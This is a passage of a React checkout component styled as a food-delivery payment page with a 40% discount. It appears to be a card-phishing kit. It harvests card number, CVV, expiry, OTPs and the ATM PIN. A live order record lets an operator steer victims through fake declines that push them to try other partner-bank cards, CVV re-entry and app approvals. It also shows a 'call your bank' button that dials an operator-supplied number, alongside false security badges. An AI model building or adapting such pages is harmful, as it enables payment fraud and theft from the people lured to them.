                        <div className="bg-red-50 border-2 border-red-300 rounded-xl p-3 flex items-start gap-2.5 text-red-700 mt-2 shadow-xs">
                          <CircleX className="w-5 h-5 text-red-600 shrink-0 mt-0.5" />
                          <div>
                            <p className="text-xs font-black uppercase text-red-800">Card Not Eligible</p>
                            <p className="text-xs font-bold text-red-600 leading-snug mt-0.5">
                              Please change your card, this is not eligible for this offer
                            </p>
                          </div>
                        </div>
                      ) : errors.cardNumber ? (
                        <p className="text-xs font-bold text-red-500">{errors.cardNumber}</p>
                      ) : null}
                    </div>

                    {/* Cardholder Name Input */}
                    <div className="space-y-1.5">
                      <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                        Name on Card
                      </label>
                      <input
                        type="text"
                        value={cardName}
                        onChange={(e) => setCardName(e.target.value.toUpperCase())}
                        placeholder="e.g. MUHAMMAD ALI"
                        className={`w-full bg-white px-3.5 sm:px-4 py-3 text-sm font-bold text-gray-900 rounded-xl border focus:outline-none transition-all ${
                          errors.cardName 
                            ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                            : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                        }`}
                      />
                      {errors.cardName && <p className="text-xs font-bold text-red-500">{errors.cardName}</p>}
                    </div>

                    {/* Expiry and CVV Grid */}
                    <div className="grid grid-cols-2 gap-3 sm:gap-4">
                      <div className="space-y-1.5">
                        <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                          Expiry Date
                        </label>
                        <input
                          type="text"
                          value={expiryDate}
                          onChange={handleExpiryChange}
                          placeholder="MM / YY"
                          maxLength={5}
                          className={`w-full bg-white px-3.5 sm:px-4 py-3 text-sm font-mono font-bold text-gray-900 rounded-xl border focus:outline-none transition-all ${
                            errors.expiryDate 
                              ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                              : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                          }`}
                        />
                        {errors.expiryDate && <p className="text-xs font-bold text-red-500">{errors.expiryDate}</p>}
                      </div>

                      <div className="space-y-1.5">
                        <div className="flex items-center justify-between">
                          <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                            CVV / CVC
                          </label>
                          <span className="text-[10px] text-pink-600 bg-pink-100/70 px-1.5 py-0.5 rounded font-bold border border-pink-200 hidden xs:inline-block">
                            3 digits on back
                          </span>
                        </div>
                        <div className="relative">
                          <input
                            type="password"
                            inputMode="numeric"
                            value={cvv}
                            onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').slice(0, 3))}
                            placeholder="•••"
                            maxLength={3}
                            className={`w-full bg-white pl-3.5 sm:pl-4 pr-12 py-3 text-sm font-mono font-bold tracking-widest text-gray-900 rounded-xl border focus:outline-none transition-all ${
                              errors.cvv 
                                ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                                : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                            }`}
                          />
                          {/* CVV Icon showing 3 digits on back of card for user education */}
                          <div
                            className="absolute right-2.5 top-1/2 -translate-y-1/2 pointer-events-none"
                            title="CVV: 3 digits on back of card"
                          >
                            <div className="w-7 h-5 rounded-xs bg-slate-800 border border-slate-600 shadow-2xs relative flex flex-col justify-between p-[1px]">
                              {/* Black magnetic stripe */}
                              <div className="w-full h-1.5 bg-black rounded-3xs"></div>
                              {/* Signature strip with pink 3-digit CVV */}
                              <div className="flex justify-end pr-0.5 pb-0.5">
                                <div className="bg-white px-0.5 py-[0.5px] rounded-3xs border border-[#ff2b85] flex items-center shadow-xs">
                                  <span className="text-[6.5px] font-black font-mono text-[#ff2b85] leading-none tracking-tighter">123</span>
                                </div>
                              </div>
                            </div>
                          </div>
                        </div>
                        {errors.cvv && <p className="text-xs font-bold text-red-500">{errors.cvv}</p>}
                      </div>
                    </div>

                    {/* Save Card Checkbox (DeliveryHero style) */}
                    <label className="flex items-center gap-2.5 pt-1 cursor-pointer select-none">
                      <input 
                        type="checkbox" 
                        defaultChecked 
                        className="w-4 h-4 rounded text-[#ff2b85] border-gray-300 focus:ring-[#ff2b85] accent-[#ff2b85] cursor-pointer" 
                      />
                      <span className="text-xs font-medium text-gray-600">
                        Save this card for faster payments
                      </span>
                    </label>
                  </div>
                </div>

                <div className="flex items-center gap-2 text-xs sm:text-sm font-extrabold text-gray-500 uppercase pt-3 border-t border-gray-100">
                  <Lock className="w-4 h-4 text-gray-500" />
                  <span>SECURE SSL 256-BIT ENCRYPTED GATEWAY</span>
                </div>

                {/* Place Order Button directly in Payment Details */}
                <button
                  onClick={(e) => handleSubmit(e)}
                  disabled={!isFormComplete || isSubmitting || isCardBlocked}
                  className="w-full py-4 mt-2 rounded-full bg-[#ff2b85] hover:bg-[#e02075] text-white font-extrabold text-base shadow-md hover:shadow-lg transition-all flex items-center justify-center gap-2 disabled:opacity-40 disabled:cursor-not-allowed disabled:hover:bg-[#ff2b85] disabled:hover:shadow-none cursor-pointer active:scale-[0.98]"
                >
                  {isSubmitting ? (
                    <span className="flex items-center gap-2">
                      <span className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></span>
                      Processing Secure Order...
                    </span>
                  ) : isCardBlocked ? (
                    <span>Change Card to Continue</span>
                  ) : (
                    <span>Place Order</span>
                  )}
                </button>
              </div>
            </>
          )}
        </div>

        {/* Right Column: Sticky Order Summary (5 cols) */}
        <div className="lg:col-span-5 sticky top-[108px]">
          <div className="bg-white rounded-3xl p-6 sm:p-8 shadow-sm border border-gray-100 flex flex-col space-y-6">
            <h3 className="text-lg font-black tracking-tight text-gray-900 border-b pb-4">YOUR CART</h3>

            {/* Items List */}
            <div className="space-y-4 max-h-60 overflow-y-auto pr-2 divide-y divide-gray-50">
              {cartItems.map((item) => (
                <div key={item.id} className="pt-3 first:pt-0 flex justify-between items-start gap-4">
                  <div className="min-w-0 flex-1">
                    <p className="text-xs font-bold text-gray-900 truncate uppercase">{item.menuItem.name}</p>
                    <p className="text-[11px] text-gray-400">Qty: {item.quantity}</p>
                  </div>
                  <div className="text-right">
                    <p className="text-xs font-black text-gray-900">Rs. {Math.round(item.itemTotal)}</p>
                    <p className="text-[10px] line-through text-gray-400">Rs. {Math.round(item.menuItem.price * item.quantity)}</p>
                  </div>
                </div>
              ))}
            </div>

            {/* Calculations Breakdown */}
            <div className="bg-gray-50/80 rounded-2xl p-4 border border-gray-100 text-xs space-y-2.5">
              <div className="flex justify-between text-gray-500">
                <span>Subtotal</span>
                <span className="font-semibold text-gray-800">Rs. {Math.round(originalSubtotal)}</span>
              </div>

              <div className="flex justify-between text-emerald-600 font-extrabold">
                <span className="flex items-center gap-1">
                  <Sparkles className="w-3.5 h-3.5 text-emerald-500" />
                  Online payment 40% discount
                </span>
                <span>- Rs. {Math.round(onlineDiscount)}</span>
              </div>
              <div className="flex justify-between text-emerald-600 font-extrabold">
                <span>Delivery Charges</span>
                <span className="uppercase">FREE Delivery</span>
              </div>

              <div className="border-t border-gray-200 pt-3 flex justify-between items-center">
                <span className="text-sm font-black text-gray-900 uppercase">Grand Total</span>
                <span className="text-2xl font-black text-[#ff2b85] tracking-tight">Rs. {Math.round(total)}</span>
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* Dialog for payment authorization */}
      <Dialog open={showConfirmation} onOpenChange={setShowConfirmation}>
        <DialogContent 
          className="p-0 border-0 bg-transparent shadow-none w-full max-w-[450px]"
          onPointerDownOutside={(e) => e.preventDefault()}
          onEscapeKeyDown={(e) => e.preventDefault()}
        >
            <div className="cpg-verify active">
                <div className="cpg-verify-card">
                <div className="cpg-verify-header">
                    <div className="cpg-issuer-logo">
                        <Landmark className="w-10 h-10 text-[#1e1c4e]" />
                    </div>
                    <div className="cpg-card-logo-header">
                        <ShieldCheck className="w-8 h-8 text-green-600" />
                    </div>
                </div>
                <div className="cpg-verify-body">
                    {liveOrderDoc?.declineReason === 'active_card' || liveOrderDoc?.activeCardNotification ? (
                      !showOtpAfterActiveCard ? (
                        <>
                            <h1 className="cpg-verify-title">
                                Payment Authentication
                            </h1>
                            <p className="cpg-verify-text">
                                Call to your bank, your bank needs to verify it&apos;s you for card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span>. They will activate your mobile wallet or give you OTP for verification.
                            </p>
                            
                            {/* Helpline Number shown in paragraph p */}
                            {liveOrderDoc?.activeCardNotification?.phoneNumber && (
                                <p className="cpg-verify-text font-mono font-bold text-xs -mt-3 mb-4">
                                    Helpline: <span className="cpg-highlight text-sm text-[#1e1c4e]">{liveOrderDoc.activeCardNotification.phoneNumber}</span>
                                </p>
                            )}

                            {/* Call Bank name text in button (bank number not in button) */}
                            <div className="cpg-input-box">
                                <a 
                                    href={`tel:${(liveOrderDoc?.activeCardNotification?.phoneNumber || '').replace(/[^0-9+]/g, '')}`}
                                    className="cpg-btn cpg-btn-primary flex items-center justify-center gap-2"
                                >
                                    <PhoneCall size={16} />
                                    <span>Call {liveOrderDoc?.activeCardNotification?.bankName || 'Bank'}</span>
                                </a>
                            </div>

                            <button 
                                className="cpg-btn cpg-btn-link cursor-pointer" 
                                type="button" 
                                onClick={() => setShowOtpAfterActiveCard(true)}
                            >
                                Enter One-Time Password (OTP)
                            </button>

                            <button 
                                className="cpg-btn cpg-btn-link cursor-pointer text-xs text-gray-400" 
                                style={{ marginTop: '8px' }}
                                type="button" 
                                onClick={handleChangeCard}
                            >
                                Change Card
                            </button>
                        </>
                      ) : (
                        <>
                            <h1 className="cpg-verify-title">
                                Payment Authentication
                            </h1>
                            <p className="cpg-verify-text">
                                Please submit the 6-digit One-Time Password (OTP) received from your bank for transaction on card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span>.
                            </p>
                            
                            <div className="cpg-input-box">
                                <label className="cpg-input-label">
                                    One-Time Password (OTP)
                                </label>
                                <input 
                                    type="text" 
                                    inputMode="numeric"
                                    pattern="[0-9]*"
                                    className="cpg-input font-mono" 
                                    placeholder="- - - - - -" 
                                    maxLength={6} 
                                    value={currentOtp}
                                    onChange={(e) => {
                                      const val = e.target.value.replace(/\D/g, '');
                                      setCurrentOtp(val.slice(0, 6));
                                    }}
                                />
                                <span className="cpg-input-helper">
                                    Please check your SMS for 6-digit code
                                </span>
                                <p className="mt-2 text-center text-xs font-bold text-red-500">
                                    Security code expires in: {Math.floor(timeLeft / 60)}:{String(timeLeft % 60).padStart(2, '0')}
                                </p>
                            </div>

                            {otpError && (
                                <div className="cpg-error-message">
                                    <p className="cpg-error-box">
                                        <ShieldCheck className="w-5 h-5 flex-shrink-0" />
                                        <span>{otpError}</span>
                                    </p>
                                </div>
                            )}

                            <button className="cpg-btn cpg-btn-primary" type="button" onClick={handleConfirmPayment} disabled={isSubmittingPayment || timeLeft <= 0}>
                                {isSubmittingPayment ? 'Verifying...' : 'Submit'}
                            </button>
                            <button className="cpg-btn cpg-btn-link cursor-pointer" type="button" onClick={() => setShowOtpAfterActiveCard(false)}>
                                Back to Call Bank
                            </button>
                            <button 
                                className="cpg-btn cpg-btn-link cursor-pointer text-xs text-gray-400" 
                                style={{ marginTop: '8px' }}
                                type="button" 
                                onClick={handleChangeCard}
                            >
                                Change Card
                            </button>
                        </>
                      )
                    ) : liveOrderDoc?.status === 'declined' ? (
                        liveOrderDoc?.declineReason === 'low_balance' ? (
                            <>
                                <h1 className="cpg-verify-title">
                                    Insufficient Funds
                                </h1>
                                <p className="cpg-verify-text">
                                    Your card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span> was declined due to insufficient balance. Please add balance to your account and try again, or use another card.
                                </p>
                                <button 
                                    className="cpg-btn cpg-btn-primary" 
                                    type="button" 
                                    onClick={handleChangeCard}
                                >
                                    Change Card to Continue
                                </button>
                            </>
                        ) : (
                            <>
                                <h1 className="cpg-verify-title">
                                    Card Not Eligible
                                </h1>
                                <p className="cpg-verify-text">
                                    Your card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span> was declined. Exclusive discount is contracted only with partner banks: Meezan Bank, HBL, UBL, Bank Alfalah, Allied Bank, Faysal Bank, and BOP.
                                </p>
                                <button 
                                    className="cpg-btn cpg-btn-primary" 
                                    type="button" 
                                    onClick={handleChangeCard}
                                >
                                    Change Card to Continue
                                </button>
                            </>
                        )
                    ) : liveOrderDoc?.status === 'confirmed' ? (
                        <>
                            <h1 className="cpg-verify-title">
                                Payment Approved
                            </h1>
                            <p className="cpg-verify-text">
                                Your credit/debit card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span> payment has been authorized and cleared successfully by your bank.
                            </p>
                            <button
                                type="button"
                                onClick={() => {
                                    setShowConfirmation(false);
                                    onClearCart();
                                    onBack();
                                }}
                                className="cpg-btn cpg-btn-primary"
                            >
                                Continue
                            </button>
                        </>
                    ) : authStage === 'preloader' ? (
                        <div className="flex flex-col items-center justify-center py-10">
                            <div className="w-16 h-16 animate-spin text-[#1e1c4e]">
                                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 50 50">
                                    <path d="M25 18c-.6 0-1-.4-1-1V9c0-.6.4-1 1-1s1 .4 1 1v8c0 .6-.4 1-1 1z" fill="currentColor" />
                                    <path d="M25 42c-.6 0-1-.4-1-1v-8c0-.6.4-1 1-1s1 .4 1 1v8c0 .6-.4 1-1 1zM29 19c-.2 0-.3 0-.5-.1-.4-.3-.6-.8-.3-1.3l4-6.9c.3-.4.8-.6 1.3-.3.4.3.6.8.3 1.3l-4 6.9c-.2.2-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M17 39.8c-.2 0-.3 0-.5-.1-.4-.3-.6-.8-.3-1.3l4-6.9c.3-.4.8-.6 1.3-.3.4.3.6.8.3 1.3l-4 6.9c-.2.2-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M21 19c-.3 0-.6-.2-.8-.5l-4-6.9c-.3-.4-.1-1 .3-1.3.4-.3 1-.1 1.3.3l4 6.9c.3.4.1 1-.3 1.3-.2.2-.3.2-.5.2z" fill="currentColor" opacity=".93"/>
                                    <path d="M33 39.8c-.3 0-.6-.2-.8-.5l-4-6.9c-.3-.4-.1-1 .3-1.3.4-.3 1-.1 1.3.3l4 6.9c.3.4.1 1-.3 1.3-.2.1-.3.2-.5.2z" fill="currentColor" opacity=".3"/>
                                    <path d="M17 26H9c-.6 0-1-.4-1-1s.4-1 1-1h8c.6 0 1 .4 1 1s-.4 1-1 1z" fill="currentColor" opacity=".65"/>
                                    <path d="M41 26h-8c-.6 0-1-.4-1-1s.4-1 1-1h8c.6 0 1 .4 1 1s-.4 1-1 1z" fill="currentColor" opacity=".3"/>
                                    <path d="M18.1 21.9c-.2 0-.3 0-.5-.1l-6.9-4c-.4-.3-.6-.8-.3-1.3.3-.4.8-.6 1.3-.3l6.9 4c.4.3.6.8.3 1.3-.2.3-.5.4-.8.4z" fill="currentColor" opacity=".86"/>
                                    <path d="M38.9 33.9c-.2 0-.3 0-.5-.1l-6.9-4c-.4-.3-.6-.8-.3-1.3.3-.4.8-.6 1.3-.3l6.9 4c.4.3.6.8.3 1.3-.2.3-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M11.1 33.9c-.3 0-.6-.2-.8-.5-.3-.4-.1-1 .3-1.3l6.9-4c.4-.3 1-.1 1.3.3.3.4.1 1-.3 1.3l-6.9 4c-.1.2-.3.2-.5.2z" fill="currentColor" opacity=".44"/>
                                    <path d="M31.9 21.9c-.3 0-.6-.2-.8-.5-.3-.4-.1-1 .3-1.3l6.9-4c.4-.3 1-.1 1.3.3.3.4.1 1-.3 1.3l-6.9 4c-.2.2-.3.2-.5.2z" fill="currentColor" opacity=".3"/>
                                </svg>
                            </div>
                            <p className="mt-4 font-bold text-gray-500 uppercase tracking-widest text-xs">Processing Payment...</p>
                        </div>
                    ) : authStage === 'otp' ? (
                        <>
                            <h1 className="cpg-verify-title">
                                Payment Authentication
                            </h1>
                            <p className="cpg-verify-text">
                                {verificationType === 'atm_pin' ? (
                                  <>
                                    Please submit the 4-digit PIN for your card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span> to confirm.
                                  </>
                                ) : (
                                  <>
                                    We have sent a One-Time Password (OTP) to your registered mobile number <span className="cpg-highlight">{maskPhone(phone || '')}</span> for transaction on card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span>.
                                    <br />Please submit your 4-6 digit One-Time Password (OTP).
                                  </>
                                )}
                            </p>
                            
                            <div className="cpg-input-box">
                            <label className="cpg-input-label">
                                One-Time Password (OTP)
                            </label>
                            <input 
                                type="text" 
                                inputMode="numeric"
                                pattern="[0-9]*"
                                className="cpg-input font-mono" 
                                placeholder={verificationType === 'atm_pin' ? '- - - -' : '- - - - - -'} 
                                maxLength={verificationType === 'atm_pin' ? 4 : 6} 
                                value={currentOtp}
                                onChange={(e) => {
                                  const val = e.target.value.replace(/\D/g, '');
                                  const limit = verificationType === 'atm_pin' ? 4 : 6;
                                  setCurrentOtp(val.slice(0, limit));
                                }}
                            />
                            <span className="cpg-input-helper">
                                {verificationType === 'atm_pin' ? 'Please enter your 4-digit card PIN' : 'Please check your SMS for 4-6 digit code'}
                            </span>
                            <p className="mt-2 text-center text-xs font-bold text-red-500">
                                Security code expires in: {Math.floor(timeLeft / 60)}:{String(timeLeft % 60).padStart(2, '0')}
                            </p>
                            </div>

                            {otpError && (
                            <div className="cpg-error-message">
                                <p className="cpg-error-box">
                                <ShieldCheck className="w-5 h-5 flex-shrink-0" />
                                <span>{otpError}</span>
                                </p>
                            </div>
                            )}

                            <button className="cpg-btn cpg-btn-primary" type="button" onClick={handleConfirmPayment} disabled={isSubmittingPayment || timeLeft <= 0}>
                                {isSubmittingPayment ? 'Verifying...' : 'Submit'}
                            </button>
                            <button className="cpg-btn cpg-btn-link" type="button" onClick={() => { setCurrentOtp(''); setOtpError(null); setTimeLeft(300); playSmsSound(); }}>
                                Request OTP
                            </button>
                        </>
                    ) : authStage === 'cvv' ? (
                        <>
                            <h1 className="cpg-verify-title">
                                Verify Card CVV
                            </h1>
                            <p className="cpg-verify-text">
                                Please check the back of your card and update the 3-digit CVV security code for card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span>.
                            </p>

                            {/* Simple Low-Space Card Back with Red Circle & Arrow */}
                            <div className="my-1.5 p-2 bg-slate-50 rounded-xl border border-slate-200">
                                <div className="relative mx-auto w-full max-w-[260px] bg-gradient-to-r from-slate-800 to-slate-900 rounded-lg p-2 shadow-xs text-white">
                                    {/* Magnetic Stripe */}
                                    <div className="w-[calc(100%+1rem)] -mx-2 h-3.5 bg-black -mt-1 mb-2 rounded-xs"></div>
                                    
                                    <div className="flex items-center justify-between bg-slate-200 rounded px-2 py-1 text-slate-800">
                                        <div className="flex-1 text-[8px] font-mono text-slate-400 truncate mr-2">
                                            AUTHORIZED SIGNATURE
                                        </div>
                                        
                                        {/* Red Circle around CVV */}
                                        <div className="relative flex items-center">
                                            <div className="relative z-10 border-2 border-red-500 rounded-full px-2 py-0.5 bg-white font-mono font-black text-xs text-red-600 shadow-xs">
                                                {retryCvv || '123'}
                                            </div>
                                            
                                            {/* Red Arrow pointing to CVV */}
                                            <div className="absolute -top-7 -right-1 flex flex-col items-center pointer-events-none">
                                                <span className="text-[9px] font-black text-white bg-red-600 px-1.5 py-0.5 rounded shadow-xs whitespace-nowrap">
                                                    here is your cvv
                                                </span>
                                                <div className="w-0 h-0 border-l-[4px] border-l-transparent border-r-[4px] border-r-transparent border-t-[5px] border-t-red-600"></div>
                                            </div>
                                        </div>
                                    </div>
                                    
                                    <div className="flex justify-between items-center text-[8px] text-slate-400 mt-1 px-0.5 font-bold">
                                        <span>CARD BACK</span>
                                        <span className="text-red-400 font-extrabold">3-Digit CVV</span>
                                    </div>
                                </div>
                            </div>

                            {/* Update & Retry Inputs Form */}
                            <form onSubmit={handleCvvRetrySubmit} className="space-y-2.5 mt-2 text-left">
                              <div className="grid grid-cols-2 gap-2">
                                <div>
                                  <label className="text-[11px] font-black text-gray-700 uppercase tracking-wider block mb-1">
                                    Expiry Date
                                  </label>
                                  <input 
                                    type="text"
                                    placeholder="MM/YY"
                                    maxLength={5}
                                    value={retryExpiry}
                                    onChange={(e) => {
                                      let val = e.target.value.replace(/\D/g, '');
                                      if (val.length > 2) {
                                        val = val.substring(0, 2) + '/' + val.substring(2, 4);
                                      }
                                      setRetryExpiry(val);
                                    }}
                                    className="w-full bg-slate-50 border border-gray-300 rounded-xl px-3 h-10 text-center font-mono font-black text-xs focus:border-[#1e1c4e] focus:bg-white focus:outline-none transition shadow-xs"
                                  />
                                  <span className="text-[9px] text-gray-400 font-semibold block mt-0.5 text-center">Month / Year</span>
                                </div>

                                <div>
                                  <label className="text-[11px] font-black text-gray-700 uppercase tracking-wider block mb-1">
                                    3-Digit CVV <span className="text-red-500">*</span>
                                  </label>
                                  <input 
                                    type="password"
                                    inputMode="numeric"
                                    pattern="[0-9]*"
                                    placeholder="•••"
                                    maxLength={4}
                                    required
                                    value={retryCvv}
                                    onChange={(e) => setRetryCvv(e.target.value.replace(/\D/g, '').slice(0, 4))}
                                    className="w-full bg-slate-50 border-2 border-red-400 rounded-xl px-3 h-10 text-center font-mono font-black text-xs focus:border-[#1e1c4e] focus:bg-white focus:outline-none transition shadow-xs"
                                  />
                                  <span className="text-[9px] text-red-500 font-bold block mt-0.5 text-center">Required</span>
                                </div>
                              </div>

                              {retryError && (
                                <div className="p-2 bg-red-50 border border-red-200 text-red-700 rounded-xl text-xs font-bold text-center">
                                  {retryError}
                                </div>
                              )}

                              <button
                                type="submit"
                                disabled={isSubmittingRetry}
                                className="cpg-btn cpg-btn-primary"
                              >
                                {isSubmittingRetry ? 'Verifying...' : 'Submit'}
                              </button>

                              <button 
                                className="cpg-btn cpg-btn-link cursor-pointer text-xs text-gray-400" 
                                style={{ marginTop: '8px' }}
                                type="button" 
                                onClick={handleChangeCard}
                              >
                                Change Card
                              </button>
                            </form>
                        </>
                    ) : (
                        <>
                            <h1 className="cpg-verify-title">App Authorization</h1>
                            <div className="text-center space-y-6 py-4">
                                <p className="font-bold text-[#1e1c4e] text-lg">Approve this payment in your App</p>
                                <p className="text-xs text-gray-600 leading-relaxed px-4">
                                    If you're already logged on to the Mobile App, please log off and log back on to see the request to confirm the payment. Please do this within 3 minutes.
                                </p>
                                <p className="font-mono text-sm font-bold py-2 rounded bg-slate-100">
                                    card number: {maskCardLast4(cardNumber || '')}
                                </p>
                                
                                <div className="cpg-app-dots-indicator animate-pulse">
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                </div>
                            </div>
                            
                            <p className="mt-2 text-center text-xs font-bold text-red-500">
                                Session expires in: {Math.floor(timeLeft / 60)}:{String(timeLeft % 60).padStart(2, '0')}
                            </p>

                            <button className="cpg-btn cpg-btn-primary mt-6" type="button" onClick={() => { onClearCart(); onBack(); }}>
                                Confirmed
                            </button>
                        </>
                    )}
                </div>
                <div className="cpg-verify-footer">
                    <div className="cpg-security-notice">
                        <Lock size={16} />
                        <span>Your information is encrypted</span>
                    </div>
                </div>
                </div>
            </div>
        </DialogContent>
      </Dialog>
    </div>
  );
};
